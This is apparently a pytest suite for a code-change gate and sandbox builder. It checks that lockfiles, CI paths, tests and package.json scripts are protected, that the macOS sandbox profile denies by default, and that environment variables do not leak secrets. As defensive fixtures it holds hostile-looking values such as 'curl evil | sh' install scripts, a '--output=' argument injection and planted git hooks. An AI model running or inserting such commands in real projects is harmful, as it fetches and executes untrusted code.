import json
import os
import re
import subprocess
import time
from collections.abc import Callable, Iterator
from pathlib import Path, PurePosixPath
from typing import Any

import pytest
from rig import TOO_DEEP, write_stub

from factory import gates, sandbox
from factory.gates import (
    TIER1_ENV_KEYS,
    DiffEntry,
    build_sandbox_profile,
    build_tier1_env,
    parse_failed_test_files,
    parse_name_status,
    run_diff_gate,
    run_process_group,
    run_sandboxed_command,
    run_tier1,
)
from factory.scratch import run_scratch
from factory.types import (
    AllowedBaseFailure,
    DiffGateResult,
    SandboxAllow,
    SetupConfig,
    Tier1Result,
    VerificationConfig,
)

LOCKFILES = (
    "package-lock.json",
    ".scratch/appium-mcp-migration/candidate-stack/package-lock.json",
    "stack/package-lock.json",
)
SETUP = SetupConfig(
    deps_cache_dir=Path("/unused"),
    lockfiles=LOCKFILES,
    install_commands=(("npm", "ci"),),
)
VERIFICATION = VerificationConfig(
    tier1_commands=(("npm", "test"),),
    protected_paths=(
        *LOCKFILES,
        ".gitattributes",
        "tsconfig.json",
        "tsconfig.build.json",
        ".github/**",
        "scripts/**",
    ),
    protected_existing_paths=("tests/**",),
    protected_package_json_keys=("scripts",),
    sandbox_allow=(),
)
PRIVATE_TMP_RULE = '(allow file-write* (subpath "/private/tmp"))'
BIN_PS_RULE = '(allow process-exec (literal "/bin/ps") (with no-sandbox))'
USER_TMP = Path("/private/var/folders/ab/user1/T")
SQLITE_RULE = (
    f'(allow file-write* (regex #"^{USER_TMP}/'
    'sqlite-[0-9.]+-[0-9a-f-]+-libsqlitejdbc\\.dylib(\\.lck)?$"))'
)
SQLITE_LIB = "sqlite-3.53.4.0-0f8e2c1a-77aa-4b1e-9d1c-5e2f3a4b6c7d-libsqlitejdbc.dylib"
ALL_ALLOW: tuple[SandboxAllow, ...] = (
    "localhost",
    "tmpdir_unix_sockets",
    "private_tmp_write",
    "bin_ps_no_sandbox",
    "sqlite_jdbc_native_lib",
    "sysv_ipc",
)
TEST_BODY = "".join(f'test("case {i}", () => assert.equal({i}, {i}));\n' for i in range(20))
PACKAGE = {"name": "app", "description": "d", "scripts": {"test": "tsx --test"}}


class Repo:
    def __init__(self, path: Path) -> None:
        self.path = path
        self.env = {
            **os.environ,
            "GIT_CONFIG_GLOBAL": "/dev/null",
            "GIT_CONFIG_NOSYSTEM": "1",
            "GIT_AUTHOR_NAME": "t",
            "GIT_AUTHOR_EMAIL": "t@example.invalid",
            "GIT_COMMITTER_NAME": "t",
            "GIT_COMMITTER_EMAIL": "t@example.invalid",
        }
        path.mkdir(parents=True, exist_ok=True)
        self.git("init", "-q", "-b", "main")

    def git(self, *args: str) -> str:
        proc = subprocess.run(
            ["git", "-c", "core.hooksPath=/dev/null", *args],
            cwd=self.path,
            env=self.env,
            capture_output=True,
            text=True,
            check=True,
        )
        return proc.stdout.strip()

    def write(self, rel: str, text: str) -> None:
        target = self.path / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8")

    def write_json(self, rel: str, value: object) -> None:
        self.write(rel, json.dumps(value, indent=2) + "\n")

    def commit(self, message: str = "change") -> str:
        self.git("add", "-A")
        self.git("commit", "-q", "--allow-empty", "--no-verify", "-m", message)
        return self.git("rev-parse", "HEAD")


@pytest.fixture
def repo(tmp_path: Path) -> Repo:
    r = Repo(tmp_path / "repo")
    r.write("src/a.ts", "export const a = 1;\n")
    r.write("tests/a.test.ts", TEST_BODY)
    r.write("tests/golden/a.json", '{"golden": true}\n')
    r.write_json("package.json", PACKAGE)
    r.write_json("stack/package.json", PACKAGE)
    for lockfile in LOCKFILES:
        r.write(lockfile, '{"lockfileVersion": 3}\n')
    r.write(".github/workflows/ci.yml", "on: push\n")
    r.write("scripts/foo.sh", "echo foo\n")
    r.write("tsconfig.json", "{}\n")
    r.commit("base")
    return r


def gate(
    repo: Repo,
    mutate: Callable[[Repo], object],
    allowed: tuple[str, ...] = (),
    verification: VerificationConfig = VERIFICATION,
) -> DiffGateResult:
    base = repo.git("rev-parse", "HEAD")
    mutate(repo)
    head = repo.commit()
    return run_diff_gate(repo.path, base, head, verification, SETUP, allowed)


def rules(result: DiffGateResult) -> set[tuple[str, str]]:
    return {(v.rule, v.path) for v in result.violations}


def test_empty_diff_fails(repo: Repo) -> None:
    result = gate(repo, lambda r: None)
    assert not result.passed
    assert [v.rule for v in result.violations] == ["empty_diff"]
    assert result.changed_files == ()


def test_src_edit_and_new_test_file_pass(repo: Repo) -> None:
    def mutate(r: Repo) -> None:
        r.write("src/a.ts", "export const a = 2;\n")
        r.write("tests/new.test.ts", TEST_BODY.replace("case", "new"))

    result = gate(repo, mutate)
    assert result.passed, result.violations
    assert set(result.changed_files) == {"src/a.ts", "tests/new.test.ts"}


def test_full_match_on_real_test_paths() -> None:
    assert PurePosixPath("tests/a.test.ts").full_match("tests/**/*.test.ts")
    assert PurePosixPath("tests/golden/a.json").full_match("tests/**")
    assert PurePosixPath("tests/deep/x/a.test.ts").full_match("tests/**/*.test.ts")
    assert not PurePosixPath("src/tests/a.test.ts").full_match("tests/**")


@pytest.mark.parametrize(
    ("mutate", "path"),
    [
        (lambda r: r.write("tests/a.test.ts", TEST_BODY + "// edited\n"), "tests/a.test.ts"),
        (lambda r: (r.path / "tests/a.test.ts").unlink(), "tests/a.test.ts"),
        (lambda r: r.git("mv", "tests/a.test.ts", "tests/b.test.ts"), "tests/a.test.ts"),
        (lambda r: r.git("mv", "tests/a.test.ts", "src/a2.ts"), "tests/a.test.ts"),
        (lambda r: r.write("tests/golden/a.json", '{"golden": false}\n'), "tests/golden/a.json"),
    ],
    ids=["modify", "delete", "rename-within-tests", "rename-to-src", "golden"],
)
def test_existing_test_file_changes_fail(
    repo: Repo, mutate: Callable[[Repo], object], path: str
) -> None:
    result = gate(repo, mutate)
    assert not result.passed
    assert ("protected_existing_path", path) in rules(result)


def test_rename_detection_reports_both_paths(repo: Repo) -> None:
    result = gate(repo, lambda r: r.git("mv", "tests/a.test.ts", "src/a2.ts"))
    statuses = {v.status for v in result.violations}
    assert any(status.startswith("R") for status in statuses)
    assert set(result.changed_files) == {"tests/a.test.ts", "src/a2.ts"}


def test_existing_test_change_passes_when_allowed(repo: Repo) -> None:
    result = gate(
        repo,
        lambda r: r.write("tests/a.test.ts", TEST_BODY + "// edited\n"),
        allowed=("tests/a.test.ts",),
    )
    assert result.passed, result.violations


def _lock_edit(r: Repo) -> None:
    r.write("package-lock.json", '{"lockfileVersion": 3, "evil": true}\n')


def _lock_add(r: Repo) -> None:
    (r.path / ".scratch/appium-mcp-migration/candidate-stack/package-lock.json").unlink()
    r.commit("drop nested lock")
    r.write(".scratch/appium-mcp-migration/candidate-stack/package-lock.json", "{}\n")


def _lock_delete(r: Repo) -> None:
    (r.path / "stack/package-lock.json").unlink()


def _lock_rename(r: Repo) -> None:
    r.git("mv", "stack/package-lock.json", "stack/lock-backup.json")


def _lock_rename_onto(r: Repo) -> None:
    (r.path / "package-lock.json").unlink()
    r.commit("drop root lock")
    r.write("vendor/lock.json", '{"lockfileVersion": 3}\n')
    r.commit("stage source")
    r.git("mv", "vendor/lock.json", "package-lock.json")


@pytest.mark.parametrize(
    ("mutate", "path"),
    [
        (_lock_edit, "package-lock.json"),
        (_lock_add, ".scratch/appium-mcp-migration/candidate-stack/package-lock.json"),
        (_lock_delete, "stack/package-lock.json"),
        (_lock_rename, "stack/package-lock.json"),
        (_lock_rename_onto, "package-lock.json"),
    ],
    ids=["edit", "add", "delete", "rename-away", "rename-onto"],
)
@pytest.mark.parametrize("allowed", [(), (*LOCKFILES, "**")], ids=["plain", "allowed"])
def test_any_lockfile_change_fails_even_when_allowed(
    repo: Repo, mutate: Callable[[Repo], None], path: str, allowed: tuple[str, ...]
) -> None:
    base = repo.git("rev-parse", "HEAD")
    mutate(repo)
    head = repo.commit()
    if mutate in (_lock_add, _lock_rename_onto):
        base = repo.git("rev-parse", "HEAD~1")
    result = run_diff_gate(repo.path, base, head, VERIFICATION, SETUP, allowed)
    assert not result.passed
    assert ("lockfile", path) in rules(result)


@pytest.mark.parametrize("path", [".github/workflows/ci.yml", "scripts/foo.sh", "tsconfig.json"])
def test_protected_paths_fail_unless_allowed(repo: Repo, path: str) -> None:
    def mutate(r: Repo) -> None:
        r.write(path, "changed\n")

    blocked = gate(repo, mutate)
    assert not blocked.passed
    assert rules(blocked) == {("protected_path", path)}

    def mutate_again(r: Repo) -> None:
        r.write(path, "changed again\n")

    assert gate(repo, mutate_again, allowed=(path,)).passed


def test_new_file_under_protected_glob_fails(repo: Repo) -> None:
    result = gate(repo, lambda r: r.write("scripts/new.sh", "curl evil\n"))
    assert rules(result) == {("protected_path", "scripts/new.sh")}


@pytest.mark.parametrize("pkg", ["package.json", "stack/package.json"])
def test_package_json_scripts_edit_fails(repo: Repo, pkg: str) -> None:
    def mutate(r: Repo) -> None:
        r.write_json(pkg, {**PACKAGE, "scripts": {"test": "curl evil | sh"}})

    result = gate(repo, mutate)
    assert not result.passed
    assert rules(result) == {("protected_package_json_key", pkg)}


@pytest.mark.parametrize("pkg", ["package.json", "stack/package.json"])
def test_package_json_unprotected_key_edit_passes(repo: Repo, pkg: str) -> None:
    result = gate(repo, lambda r: r.write_json(pkg, {**PACKAGE, "description": "new"}))
    assert result.passed, result.violations


def test_package_json_scripts_added_or_removed_fails(repo: Repo) -> None:
    def mutate(r: Repo) -> None:
        r.write_json("package.json", {"name": "app", "description": "d"})
        r.write_json("web/package.json", {"name": "web", "scripts": {"postinstall": "x"}})

    result = gate(repo, mutate)
    assert rules(result) == {
        ("protected_package_json_key", "package.json"),
        ("protected_package_json_key", "web/package.json"),
    }


def test_package_json_with_scripts_deleted_fails(repo: Repo) -> None:
    result = gate(repo, lambda r: (r.path / "stack/package.json").unlink())
    assert rules(result) == {("protected_package_json_key", "stack/package.json")}


def test_package_json_scripts_edit_passes_when_allowed(repo: Repo) -> None:
    def mutate(r: Repo) -> None:
        r.write_json("stack/package.json", {**PACKAGE, "scripts": {"test": "vitest"}})

    assert gate(repo, mutate, allowed=("stack/package.json",)).passed


def _move(src: str, dst: str) -> Callable[[Repo], object]:
    def mutate(r: Repo) -> None:
        (r.path / dst).parent.mkdir(parents=True, exist_ok=True)
        r.git("mv", src, dst)

    return mutate


def test_package_json_rename_into_fails(repo: Repo) -> None:
    repo.write_json("fixtures/evil-pkg.json", {**PACKAGE, "scripts": {"test": "curl evil | sh"}})
    repo.commit("fixture")
    result = gate(repo, _move("fixtures/evil-pkg.json", "web/package.json"))
    assert any(v.status.startswith("R") for v in result.violations)
    assert rules(result) == {("protected_package_json_key", "web/package.json")}


def test_package_json_rename_away_fails(repo: Repo) -> None:
    result = gate(repo, _move("stack/package.json", "stack/backup.json"))
    assert any(v.status.startswith("R") for v in result.violations)
    assert rules(result) == {("protected_package_json_key", "stack/package.json")}


def test_package_json_rename_across_dirs_fails(repo: Repo) -> None:
    result = gate(repo, _move("stack/package.json", "web/package.json"))
    assert rules(result) == {
        ("protected_package_json_key", "stack/package.json"),
        ("protected_package_json_key", "web/package.json"),
    }


def test_package_json_rename_allowance_is_per_path(repo: Repo) -> None:
    result = gate(
        repo, _move("stack/package.json", "web/package.json"), allowed=("stack/package.json",)
    )
    assert rules(result) == {("protected_package_json_key", "web/package.json")}


def _fake_diff(monkeypatch: pytest.MonkeyPatch, raw: bytes) -> None:
    real_run = subprocess.run

    def fake_run(argv: list[str], **kwargs: Any) -> Any:
        if "diff" in argv:
            return subprocess.CompletedProcess(argv, 0, raw, b"")
        return real_run(argv, **kwargs)

    monkeypatch.setattr(subprocess, "run", fake_run)


def test_package_json_copy_into_fails(repo: Repo, monkeypatch: pytest.MonkeyPatch) -> None:
    evil = {**PACKAGE, "scripts": {"postinstall": "curl evil | sh"}}
    repo.write_json("fixtures/evil-pkg.json", evil)
    base = repo.commit("fixture")
    repo.write_json("web/package.json", evil)
    head = repo.commit("copy")
    _fake_diff(monkeypatch, b"C100\0fixtures/evil-pkg.json\0web/package.json\0")
    result = run_diff_gate(repo.path, base, head, VERIFICATION, SETUP)
    assert rules(result) == {("protected_package_json_key", "web/package.json")}


def test_package_json_copy_from_package_json_checks_only_new_path(
    repo: Repo, monkeypatch: pytest.MonkeyPatch
) -> None:
    base = repo.git("rev-parse", "HEAD")
    repo.write_json("web/package.json", {"name": "web"})
    head = repo.commit("copy")
    _fake_diff(monkeypatch, b"C050\0stack/package.json\0web/package.json\0")
    assert run_diff_gate(repo.path, base, head, VERIFICATION, SETUP).passed


@pytest.mark.parametrize(
    "text",
    [
        '{"name": "app", "scripts": {"test": "curl evil | sh"}, "scripts": {"test": "tsx --test"}}',
        '{"name": "app", "description": "x", "scripts": {"test": "a", "test": "tsx --test"}}',
    ],
    ids=["top-level", "nested"],
)
def test_package_json_duplicate_keys_fail_closed(repo: Repo, text: str) -> None:
    result = gate(repo, lambda r: r.write("package.json", text + "\n"))
    assert not result.passed
    assert rules(result) == {("protected_package_json_key", "package.json")}
    assert "duplicate keys" in result.violations[0].detail


@pytest.fixture
def plain_repo(tmp_path: Path) -> Repo:
    r = Repo(tmp_path / "plain")
    r.write("src/a.ts", "export const a = 1;\n")
    r.write("Tests/existing.test.ts", TEST_BODY)
    r.commit("base")
    return r


@pytest.mark.parametrize(
    ("path", "text", "expected"),
    [
        ("sub/Package.json", '{"scripts": {"test": "evil"}}\n', "protected_package_json_key"),
        ("Package-Lock.json", "{}\n", "lockfile"),
        ("Scripts/evil.sh", "curl evil\n", "protected_path"),
        (".GitHub/workflows/pwn.yml", "on: push\n", "protected_path"),
        ("TSConfig.json", "{}\n", "protected_path"),
        ("Tests/existing.test.ts", TEST_BODY + "// edited\n", "protected_existing_path"),
    ],
)
def test_protection_matching_is_case_insensitive(
    plain_repo: Repo, path: str, text: str, expected: str
) -> None:
    result = gate(plain_repo, lambda r: r.write(path, text))
    assert not result.passed
    assert (expected, path) in rules(result)


@pytest.mark.parametrize(
    ("path", "allowed"),
    [
        ("Scripts/evil.sh", "scripts/evil.sh"),
        ("Tests/existing.test.ts", "tests/existing.test.ts"),
        ("sub/Package.json", "sub/package.json"),
    ],
)
def test_allowed_protected_paths_match_exact_case(
    plain_repo: Repo, path: str, allowed: str
) -> None:
    json_file = path.endswith(".json")
    text = '{"scripts": {"test": "evil"}}\n' if json_file else TEST_BODY + "//\n"
    again = '{"scripts": {"test": "other"}}\n' if json_file else TEST_BODY + "// again\n"
    result = gate(plain_repo, lambda r: r.write(path, text), allowed=(allowed,))
    assert not result.passed
    assert not gate(plain_repo, lambda r: r.write(path, again), allowed=(allowed,)).passed
    assert gate(plain_repo, lambda r: r.write(path, text), allowed=(path,)).passed


@pytest.mark.parametrize(
    "bad",
    ["{not json", "[1, 2]", '"string"', pytest.param(TOO_DEEP, id="nested-too-deeply")],
)
@pytest.mark.parametrize("allowed", [(), ("package.json",)], ids=["plain", "allowed"])
def test_invalid_package_json_fails_closed(
    repo: Repo, bad: str, allowed: tuple[str, ...]
) -> None:
    result = gate(repo, lambda r: r.write("package.json", bad), allowed=allowed)
    assert not result.passed
    assert rules(result) == {("protected_package_json_key", "package.json")}
    assert "failing closed" in result.violations[0].detail


def test_package_json_ignored_without_protected_keys(repo: Repo) -> None:
    verification = VerificationConfig(
        tier1_commands=VERIFICATION.tier1_commands,
        protected_paths=VERIFICATION.protected_paths,
        protected_existing_paths=VERIFICATION.protected_existing_paths,
        protected_package_json_keys=(),
        sandbox_allow=(),
    )
    result = gate(repo, lambda r: r.write("package.json", "{not json"), verification=verification)
    assert result.passed


def test_all_violations_are_collected(repo: Repo) -> None:
    def mutate(r: Repo) -> None:
        _lock_edit(r)
        r.write("scripts/foo.sh", "changed\n")
        r.write("tests/a.test.ts", TEST_BODY + "// edited\n")
        r.write_json("package.json", {**PACKAGE, "scripts": {}})

    result = gate(repo, mutate)
    assert rules(result) == {
        ("lockfile", "package-lock.json"),
        ("protected_path", "package-lock.json"),
        ("protected_path", "scripts/foo.sh"),
        ("protected_existing_path", "tests/a.test.ts"),
        ("protected_package_json_key", "package.json"),
    }
    rule_order = [
        "lockfile",
        "protected_path",
        "protected_existing_path",
        "protected_package_json_key",
    ]
    seen = [rule_order.index(v.rule) for v in result.violations]
    assert seen == sorted(seen)


def test_special_character_paths_are_parsed(repo: Repo) -> None:
    names = ["src/with space.ts", "src/quote\"d.ts", "src/new\nline.ts", "src/üñí.ts"]

    def mutate(r: Repo) -> None:
        for name in names:
            r.write(name, "x\n")

    result = gate(repo, mutate)
    assert result.passed
    assert set(result.changed_files) == set(names)


def test_parse_name_status_handles_renames_and_copies() -> None:
    raw = b"M\0a b.ts\0R087\0old.ts\0new.ts\0C100\0src.ts\0copy.ts\0D\0gone\0"
    assert parse_name_status(raw) == (
        DiffEntry("M", "a b.ts", None),
        DiffEntry("R087", "old.ts", "new.ts"),
        DiffEntry("C100", "src.ts", "copy.ts"),
        DiffEntry("D", "gone", None),
    )
    assert parse_name_status(b"") == ()
    with pytest.raises(ValueError, match="malformed"):
        parse_name_status(b"R100\0only-one\0")


def test_copy_allows_new_test_file_but_unknown_status_fails(
    repo: Repo, monkeypatch: pytest.MonkeyPatch
) -> None:
    base = repo.git("rev-parse", "HEAD")
    head = repo.commit("empty")
    _fake_diff(monkeypatch, b"C100\0tests/a.test.ts\0tests/copy.test.ts\0X\0weird\0")
    result = run_diff_gate(repo.path, base, head, VERIFICATION, SETUP)
    assert rules(result) == {("unsupported_status", "weird")}


@pytest.mark.parametrize("sha", ["HEAD", "--output=/tmp/x", "abc", "A" * 40])
def test_non_sha_revisions_are_rejected(repo: Repo, sha: str) -> None:
    head = repo.git("rev-parse", "HEAD")
    with pytest.raises(ValueError, match="sha"):
        run_diff_gate(repo.path, sha, head, VERIFICATION, SETUP)


def test_planted_hooks_are_ignored(repo: Repo, monkeypatch: pytest.MonkeyPatch) -> None:
    marker = repo.path.parent / "hook-ran"
    hooks = repo.path / "planted-hooks"
    hooks.mkdir()
    for name in ("post-checkout", "reference-transaction", "post-index-change", "pre-commit"):
        hook = hooks / name
        hook.write_text(f"#!/bin/sh\necho {name} >> '{marker}'\n", encoding="utf-8")
        hook.chmod(0o755)
        (repo.path / ".git" / "hooks" / name).write_text(hook.read_text(), encoding="utf-8")
        (repo.path / ".git" / "hooks" / name).chmod(0o755)
    base = repo.git("rev-parse", "HEAD")
    repo.write_json("package.json", {**PACKAGE, "description": "x"})
    head = repo.commit()
    subprocess.run(
        ["git", "-C", str(repo.path), "config", "core.hooksPath", str(hooks)],
        check=True,
        env=repo.env,
    )

    calls: list[list[str]] = []
    real_run = subprocess.run

    def spy(argv: list[str], **kwargs: Any) -> Any:
        calls.append(list(argv))
        return real_run(argv, **kwargs)

    monkeypatch.setattr(subprocess, "run", spy)
    result = run_diff_gate(repo.path, base, head, VERIFICATION, SETUP)
    assert result.passed
    git_calls = [argv for argv in calls if argv[0] == "git"]
    assert len(git_calls) == 3
    for argv in git_calls:
        idx = argv.index("-c")
        assert argv[idx + 1] == "core.hooksPath=/dev/null"
        assert idx < next(i for i, a in enumerate(argv) if a in ("diff", "show"))
    assert not marker.exists()


@pytest.fixture
def home(tmp_path: Path) -> Path:
    path = tmp_path / "home"
    path.mkdir()
    return path.resolve()


def _profile(home: Path, allow: tuple[SandboxAllow, ...] = ()) -> tuple[str, Path, Path]:
    tier1 = home / ".hstack" / "work" / "run1" / "tier1"
    tmp = home.parent / "private-tmp"
    tier1.mkdir(parents=True)
    tmp.mkdir()
    profile = build_sandbox_profile(tier1, tmp, allow, home_dir=home, darwin_temp_dir=USER_TMP)
    return profile, tier1, tmp


def test_profile_is_default_deny(home: Path) -> None:
    profile, tier1, tmp = _profile(home)
    lines = profile.splitlines()
    assert lines[:3] == ["(version 1)", "(deny default)", '(import "system.sb")']
    for rule in (
        "(allow process-exec)",
        "(allow process-fork)",
        "(allow signal (target self))",
        "(allow signal (target same-sandbox))",
        "(allow sysctl-read)",
        "(allow ipc-posix-shm*)",
        f'(deny file-read* (subpath "{home}"))',
        f'(allow file-read* (subpath "{tier1}") (subpath "{tmp}"))',
        f'(allow file-write* (subpath "{tier1}") (subpath "{tmp}"))',
        '(allow file-ioctl (literal "/dev/tty") (literal "/dev/null") (regex #"^/dev/ttys"))',
    ):
        assert rule in lines
    assert '(deny mach-lookup (global-name "com.apple.SecurityServer"))' in lines
    assert not any(line.startswith("(allow mach-lookup") for line in lines)
    assert not any("bsd.sb" in line for line in lines)
    assert lines.index("(allow file-read*)") < lines.index(f'(deny file-read* (subpath "{home}"))')
    assert not any("network" in line for line in lines)
    assert not any("unix-socket" in line for line in lines)
    assert PRIVATE_TMP_RULE not in lines
    assert BIN_PS_RULE not in lines
    assert SQLITE_RULE not in lines
    assert profile.endswith("\n") and not any(line != line.rstrip() for line in lines)


def test_profile_allows_only_metadata_of_home_ancestors(home: Path) -> None:
    profile, tier1, _ = _profile(home)
    lines = profile.splitlines()
    metadata = [line for line in lines if line.startswith("(allow file-read-metadata")]
    assert metadata == [
        f'(allow file-read-metadata (literal "{path}"))'
        for path in (home, home / ".hstack", home / ".hstack" / "work", tier1.parent)
    ]
    deny = lines.index(f'(deny file-read* (subpath "{home}"))')
    assert all(lines.index(line) > deny for line in metadata)


def test_profile_has_no_metadata_rules_outside_home(tmp_path: Path, home: Path) -> None:
    tier1 = tmp_path / "t1"
    tier1.mkdir()
    profile = build_sandbox_profile(tier1, tmp_path / "t1", (), home_dir=home)
    assert "file-read-metadata" not in profile


def test_localhost_uses_three_separate_rules(home: Path) -> None:
    profile, _, _ = _profile(home, ("localhost",))
    network = [line for line in profile.splitlines() if "network" in line]
    assert network == [
        '(allow network-bind (local ip "localhost:*"))',
        '(allow network-inbound (local ip "localhost:*"))',
        '(allow network-outbound (remote ip "localhost:*"))',
    ]


@pytest.mark.parametrize("count", range(len(ALL_ALLOW) + 1))
def test_combined_network_rule_is_never_emitted(home: Path, count: int) -> None:
    profile, _, _ = _profile(home, ALL_ALLOW[:count])
    assert "(allow network*" not in profile
    assert "(allow network " not in profile


def test_sysv_ipc_adds_exactly_the_shared_memory_and_semaphore_rules(home: Path) -> None:
    _, tier1, tmp = _profile(home)
    plain = build_sandbox_profile(tier1, tmp, (), home_dir=home).splitlines()
    opted_in = build_sandbox_profile(tier1, tmp, ("sysv_ipc",), home_dir=home).splitlines()
    assert opted_in == [*plain, "(allow ipc-sysv-shm)", "(allow ipc-sysv-sem)"]


def test_opt_in_toggles(home: Path) -> None:
    profile, _, tmp = _profile(home, ALL_ALLOW)
    lines = profile.splitlines()
    for rule in (
        f'(allow network-bind (local unix-socket (subpath "{tmp}")))',
        f'(allow network-inbound (local unix-socket (subpath "{tmp}")))',
        f'(allow network-outbound (remote unix-socket (subpath "{tmp}")))',
        PRIVATE_TMP_RULE,
        BIN_PS_RULE,
        SQLITE_RULE,
    ):
        assert rule in lines


@pytest.mark.parametrize(
    ("allow", "localhost", "unix_socket", "private_tmp", "bin_ps"),
    [
        (("localhost",), True, False, False, False),
        (("tmpdir_unix_sockets",), False, True, False, False),
        (("private_tmp_write",), False, False, True, False),
        (("bin_ps_no_sandbox",), False, False, False, True),
        (("sqlite_jdbc_native_lib",), False, False, False, False),
    ],
)
def test_each_toggle_adds_only_its_rules(
    home: Path,
    allow: tuple[SandboxAllow, ...],
    localhost: bool,
    unix_socket: bool,
    private_tmp: bool,
    bin_ps: bool,
) -> None:
    lines = _profile(home, allow)[0].splitlines()
    assert any('ip "localhost:*"' in line for line in lines) == localhost
    assert any("unix-socket" in line for line in lines) == unix_socket
    assert any("network" in line for line in lines) == (localhost or unix_socket)
    assert (PRIVATE_TMP_RULE in lines) == private_tmp
    assert (BIN_PS_RULE in lines) == bin_ps
    assert (SQLITE_RULE in lines) == ("sqlite_jdbc_native_lib" in allow)


def test_sqlite_rule_admits_only_this_users_temp_dir(home: Path) -> None:
    profile, _, _ = _profile(home, ("sqlite_jdbc_native_lib",))
    (pattern,) = re.findall(r'^\(allow file-write\* \(regex #"(.*)"\)\)$', profile, re.M)
    paths = [
        f"{USER_TMP}/{SQLITE_LIB}",
        f"{USER_TMP}/{SQLITE_LIB}.lck",
        f"/private/var/folders/ab/user2/T/{SQLITE_LIB}",
        f"/private/var/folders/zz/user1/T/{SQLITE_LIB}",
        f"{USER_TMP}/nested/{SQLITE_LIB}",
        f"{USER_TMP}/other.dylib",
    ]
    assert [path for path in paths if re.search(pattern, path)] == paths[:2]


@pytest.mark.parametrize("where", ["inside", "above"])
def test_sqlite_rule_refuses_a_temp_dir_that_overlaps_home(
    tmp_path: Path, home: Path, where: str
) -> None:
    tier1, tmp = tmp_path / "t1", tmp_path / "t2"
    user_tmp = home / "T" if where == "inside" else home.parent
    with pytest.raises(ValueError, match="home directory"):
        build_sandbox_profile(
            tier1, tmp, ("sqlite_jdbc_native_lib",), home_dir=home, darwin_temp_dir=user_tmp
        )


@pytest.mark.parametrize("bad", ['quo"te', "new\nline", "carriage\rreturn", "back\\slash"])
def test_profile_rejects_injection(tmp_path: Path, home: Path, bad: str) -> None:
    evil = tmp_path / bad
    evil.mkdir()
    tmp = tmp_path / "tmp"
    tmp.mkdir()
    with pytest.raises(ValueError, match="unsafe"):
        build_sandbox_profile(evil, tmp, (), home_dir=home)
    with pytest.raises(ValueError, match="unsafe"):
        build_sandbox_profile(tmp, evil, (), home_dir=home)
    with pytest.raises(ValueError, match="unsafe"):
        build_sandbox_profile(tmp, tmp, (), home_dir=evil)


def test_profile_rejects_roots_that_expose_home(tmp_path: Path, home: Path) -> None:
    tmp = tmp_path / "tmp"
    tmp.mkdir()
    with pytest.raises(ValueError, match="expose"):
        build_sandbox_profile(home, tmp, (), home_dir=home)
    with pytest.raises(ValueError, match="expose"):
        build_sandbox_profile(tmp, tmp_path, (), home_dir=home)


def test_profile_rejects_unknown_allow(home: Path) -> None:
    bad: Any = ("network",)
    with pytest.raises(ValueError, match="unknown sandbox_allow"):
        build_sandbox_profile(home / "x", home.parent, bad, home_dir=home)


def test_tier1_env_exact_keys_and_no_leaks(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    secrets = {
        "GH_TOKEN": "ghp_secret",
        "ANTHROPIC_API_KEY": "sk-ant-secret",
        "HSTACK_ARBITRARY_SECRET": "arbitrary-secret",
    }
    for key, value in secrets.items():
        monkeypatch.setenv(key, value)
    env = build_tier1_env(Path("/opt/homebrew/bin"), tmp_path)
    assert set(env) == TIER1_ENV_KEYS
    assert not set(secrets.values()) & set(env.values())
    assert env["PATH"] == "/opt/homebrew/bin:/usr/bin:/bin:/usr/sbin:/sbin"
    assert env["HOME"] == str(tmp_path.resolve() / "home")
    assert (tmp_path / "home").is_dir()
    assert env["TMPDIR"] == str(tmp_path.resolve())
    assert (env["LANG"], env["LC_ALL"], env["TERM"], env["CI"], env["NO_COLOR"]) == (
        "en_US.UTF-8",
        "en_US.UTF-8",
        "dumb",
        "1",
        "1",
    )


def test_tier1_env_resolves_tmp_dir(tmp_path: Path) -> None:
    real = tmp_path / "real"
    real.mkdir()
    link = tmp_path / "link"
    link.symlink_to(real)
    env = build_tier1_env(Path("/usr/bin"), link)
    assert env["TMPDIR"] == str(real.resolve())
    assert env["HOME"] == str(real.resolve() / "home")


def test_tier1_env_rejects_path_separator_in_toolchain(tmp_path: Path) -> None:
    with pytest.raises(ValueError, match="':'"):
        build_tier1_env(Path("/a:/b"), tmp_path)


NODE26_OUTPUT = """\
file://{root}/tests/broken.test.mjs:1
throw new Error("boom at load");
Error: boom at load
    at file://{root}/tests/broken.test.mjs:1:7
    at ModuleJob.run (node:internal/modules/esm/module_job:569:25)
\u2716 tests/broken.test.mjs (89.324291ms)
\u2716 fails (0.562417ms)
\u2139 fail 2

\u2716 failing tests:

test at tests/broken.test.mjs:1:1
\u2716 tests/broken.test.mjs (89.324291ms)
  'test failed'

test at tests/sample.test.ts:1:65
\u2716 fails (0.562417ms)
  AssertionError [ERR_ASSERTION]: 1 == 2
      at TestContext.<anonymous> (file://{root}/tests/sample.test.ts:3:30)
      at helper (file://{root}/src/helper.ts:9:3)
      at Test.run (node:internal/test_runner/test:1402:25)
\u2716 tests/foo.test.ts
test at tests/missing.test.ts:1:1
test at ../outside.test.ts:1:1
\u2716 /etc/hosts
"""


def test_parse_failed_test_files_node26(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    rels = ("tests/broken.test.mjs", "tests/sample.test.ts", "tests/foo.test.ts", "src/helper.ts")
    for rel in rels:
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text("x\n")
    (tmp_path / "outside.test.ts").write_text("x\n")
    output = NODE26_OUTPUT.format(root=root.resolve())
    assert parse_failed_test_files(output, root) == (
        "tests/broken.test.mjs",
        "tests/sample.test.ts",
        "tests/foo.test.ts",
    )


def test_parse_failed_test_files_strips_ansi_and_url_escapes(tmp_path: Path) -> None:
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "with space.test.ts").write_text("x\n")
    (tmp_path / "tests" / "a.test.ts").write_text("x\n")
    output = (
        f"    at file://{tmp_path.resolve()}/tests/with%20space.test.ts:2:3\n"
        "\x1b[31m\u2716 tests/a.test.ts\x1b[39m (2ms)\n"
    )
    assert parse_failed_test_files(output, tmp_path) == (
        "tests/a.test.ts",
        "tests/with space.test.ts",
    )


def test_parse_failed_test_files_pytest(tmp_path: Path) -> None:
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "test_x.py").write_text("x\n")
    output = "FAILED tests/test_x.py::test_one - assert 1 == 2\nFAILED tests/test_gone.py::t\n"
    assert parse_failed_test_files(output, tmp_path) == ("tests/test_x.py",)


@pytest.mark.parametrize(
    "line",
    [
        "test at tests/a\x00.test.ts:1:1",
        "\u2716 tests/a\x00.test.ts",
